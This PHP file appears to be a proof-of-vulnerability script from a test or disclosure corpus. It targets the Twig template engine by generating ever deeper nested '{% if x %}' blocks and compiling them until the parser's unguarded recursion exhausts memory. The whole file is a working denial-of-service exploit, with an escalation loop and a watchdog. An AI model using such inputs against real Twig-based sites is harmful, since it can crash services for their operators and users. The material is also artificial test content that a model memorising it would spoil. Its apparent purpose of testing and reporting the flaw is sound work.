<?php
declare(strict_types=1);
/* PoV: twig / nested_if — n nested body-bearing block tags `{% if x %}…{% endif %}` — Parser::subparse recurses per tag, no depth guard
 * Amplifier: n nested body-bearing block tags `{% if x %}…{% endif %}` — Parser::subparse recurses per tag, no depth guard
 * Expected terminal signal: out-of-memory.
 *   composer install && php instances/01-nested-if/pov/main.php
 */
require __DIR__ . '/../../../vendor/autoload.php';

function generate(int $n): string {
    return str_repeat('{% if x %}', $n) . '1' . str_repeat('{% endif %}', $n);
}

function consume(string $data): void {
    $loader = new \Twig\Loader\ArrayLoader();
    $env = new \Twig\Environment($loader, ['cache' => false, 'autoescape' => false]);
    $loader->setTemplate('t', $data);
    $env->compileSource(new \Twig\Source($data, 't'));
}

/* --- self-contained escalation runtime (matches the ttt2.0 PoV output protocol) --- */
function pov_bounded(\Throwable $e): string {
    $lines = explode("\n", $e->getMessage() . "\n" . $e->getTraceAsString());
    if (count($lines) > 40) { $lines = array_slice($lines, 0, 40); }
    return implode("\n", $lines);
}
function pov_escalate(callable $generate, callable $consume): void {
    // 60s watchdog via pcntl if available; a hard fatal (OOM / stack) aborts uncaught.
    if (function_exists('pcntl_async_signals') && function_exists('pcntl_alarm')) {
        pcntl_async_signals(true);
        pcntl_signal(SIGALRM, function () {
            echo "timeout reached\n";
            flush();
            exit(3);
        });
        pcntl_alarm(60);
    }
    $level = 1;
    while (true) {
        echo "input at level {$level} started\n"; flush();
        $t0 = hrtime(true);
        $data = $generate($level);
        $genUs = intdiv(hrtime(true) - $t0, 1000);
        $t1 = hrtime(true);
        try {
            $consume($data);
            $loadUs = intdiv(hrtime(true) - $t1, 1000);
            $bytes = strlen($data);
            echo "input at level {$level} is {$bytes} bytes, generated in {$genUs}ms and consumed in {$loadUs}ms\n";
        } catch (\Throwable $e) {
            // benign per-level domain error (a guard): report and continue
            echo "--- other exception stacktrace started here --- \n";
            echo "at input level {$level} (consumption)\n";
            echo pov_bounded($e) . "\n";
            echo "--- other exception stacktrace ends here --- \n";
        }
        flush();
        $level *= 2;
    }
}

pov_escalate('generate', 'consume');
